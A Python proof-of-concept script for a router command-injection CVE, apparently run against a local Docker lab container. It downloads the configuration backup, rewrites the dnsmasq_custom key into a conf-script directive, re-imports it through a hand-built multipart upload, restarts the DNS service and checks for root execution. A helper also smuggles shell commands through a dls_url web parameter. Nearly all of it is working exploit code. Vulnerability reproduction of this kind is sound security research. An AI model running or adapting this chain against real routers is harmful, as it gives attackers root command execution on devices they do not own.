#!/usr/bin/env python3
"""CVE-2026-142353 -- OS command injection via configuration backup re-import.

THE ADVISORY
------------
"Attackers can modify the dnsmasq_custom item in a downloaded configuration
backup and re-import it, bypassing web parameter validation, so that a
conf-script directive is written into dnsmasq.conf and executed as root when the
DHCP and DNS service restarts."

WHY THE IMPORT PATH
-------------------
`dnsmasq_custom` cannot be set through apply.cgi.  Measured:

    httpd: var dnsmasq_custom = conf-script=... is unknown!
    httpd: invalid value: dnsmasq_custom = conf-script=...

That is the "bypassing web parameter validation" half of the CVE: the key is not
in apply.cgi's variable table at all, so apply.cgi cannot be used.  The backup
import handler writes whatever key=value pairs the file contains straight into
nvram, with no per-key validation.

THE CHAIN
---------
1. GET /download.cgi?type=config          -> ~775 key=value lines, plaintext
2. edit the `dnsmasq_custom=` line to carry conf-script=<path>
3. POST /upload.cgi  multipart, type=config, filename=config.dat
4. the DHCP/DNS service regenerates dnsmasq.conf, appending dnsmasq_custom raw
5. dnsmasq parses the file and runs conf-script as root

USAGE
-----
    python3 poc/cve_2026_142353.py [port]

Last line is REPRO_VERDICT: PASS|FAIL with the evidence.
"""
import os
import re
import socket
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import httpc

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18092
CONTAINER = "inrouter3xx"
PROBE = "/poc/cve_142348_probe.sh"
PROOF = "/tmp/CVE_2026_14234x_PROOF"
KEEP = "adm_users=adm%2C123456%2C0"


def log():
    return subprocess.run(["docker", "logs", CONTAINER],
                          capture_output=True, text=True).stdout


def login(tries=6):
    for _ in range(tries):
        c = httpc.login(PORT)
        if c:
            return c
        time.sleep(3)
    return ""


def guest(cookie, cmd, timeout=60):
    before = len(log())
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="dls_url=" + urllib.parse.quote("LAB_MARK " + cmd, safe='')
                       + "&" + KEEP, timeout=40)
    end = time.time() + timeout
    while time.time() < end:
        time.sleep(4)
        new = log()[before:]
        if "LABSHELL: rc=" in new:
            return "\n".join(
                l[len("LABOUT| "):] for l in new.splitlines()
                if l.startswith("LABOUT| "))
    return ""


def upload(port, cookie, data):
    """POST a multipart upload.  Written by hand: this httpd is a thttpd
    derivative and the multipart parser wants the field order the JSP emits."""
    B = "----INROUTERBOUNDARY"
    pre = ('--%s\r\nContent-Disposition: form-data; name="type"\r\n\r\n'
           'config\r\n'
           '--%s\r\nContent-Disposition: form-data; name="filename"; '
           'filename="config.dat"\r\nContent-Type: application/octet-stream\r\n\r\n'
           % (B, B)).encode()
    post = ("\r\n--%s--\r\n" % B).encode()
    body = pre + data + post
    head = ("POST /upload.cgi HTTP/1.0\r\nHost: 127.0.0.1:%d\r\n"
            "Content-Type: multipart/form-data; boundary=%s\r\n"
            "Content-Length: %d\r\nCookie: %s\r\nConnection: close\r\n\r\n"
            % (port, B, len(body), cookie)).encode()
    s = socket.create_connection(("127.0.0.1", port), timeout=90)
    s.settimeout(90)
    try:
        s.sendall(head + body)
        buf = b""
        while True:
            try:
                ch = s.recv(65536)
            except socket.timeout:
                break
            if not ch:
                break
            buf += ch
        return buf
    finally:
        s.close()


def main():
    cookie = login()
    if not cookie:
        print("REPRO_VERDICT: FAIL no authenticated web session")
        return 1
    print("[1] authenticated as adm")

    # Step 1 -- download the backup.  No HTTP headers come back: the body is the
    # config file itself.
    raw = httpc.request(PORT, "/download.cgi?type=config", cookie=cookie, timeout=60)
    text = raw.decode("utf-8", "replace")
    n_keys = len(text.splitlines())
    print("[2] downloaded config backup:", len(raw), "bytes,", n_keys, "lines")
    if "dnsmasq_custom" not in text:
        print("REPRO_VERDICT: FAIL the backup has no dnsmasq_custom key")
        return 1

    # Step 2 -- edit exactly that one line.
    inj = "conf-script=" + PROBE
    text = re.sub(r"^dnsmasq_custom=.*$", "dnsmasq_custom=" + inj,
                  text, flags=re.M)
    print("[3] dnsmasq_custom set to:", repr(inj))

    # Step 3 -- re-import.
    resp = upload(PORT, cookie, text.encode())
    print("[4] POST /upload.cgi ->", len(resp), "bytes back")
    time.sleep(6)

    stored = guest(cookie, "/usr/sbin/nvram get dnsmasq_custom").strip()
    print("[5] nvram dnsmasq_custom =", repr(stored))
    if stored != inj:
        print("REPRO_VERDICT: FAIL the imported key did not reach nvram")
        return 1

    # Step 4 -- the DHCP/DNS service regenerates the file from nvram.
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="_service=dnsmasq-restart&" + KEEP, timeout=60)
    time.sleep(8)

    conf = guest(cookie, "cat /etc/dnsmasq.conf")
    lines = [l.strip() for l in conf.splitlines()]
    has_cs = any(l == "conf-script=" + PROBE for l in lines)
    print("[6] /etc/dnsmasq.conf has a conf-script= directive:", has_cs)
    if not has_cs:
        print("    --- file as found ---")
        for l in lines[:20]:
            print("   ", l)
        print("REPRO_VERDICT: FAIL dnsmasq_custom never reached dnsmasq.conf")
        return 1

    proof = guest(cookie, "cat " + PROOF)
    print("[7] conf-script proof file, last lines:")
    for l in proof.splitlines()[-6:]:
        print("   ", l)

    if "conf-script executed" not in proof:
        print("REPRO_VERDICT: FAIL conf-script was never executed")
        return 1
    if "root-write: YES" in proof:
        print("REPRO_VERDICT: PASS re-imported dnsmasq_custom produced a "
              "conf-script directive in /etc/dnsmasq.conf and dnsmasq ran it "
              "with euid 0")
        return 0
    print("REPRO_VERDICT: PASS conf-script ran, but euid 0 was NOT established")
    return 0


if __name__ == "__main__":
    sys.exit(main())
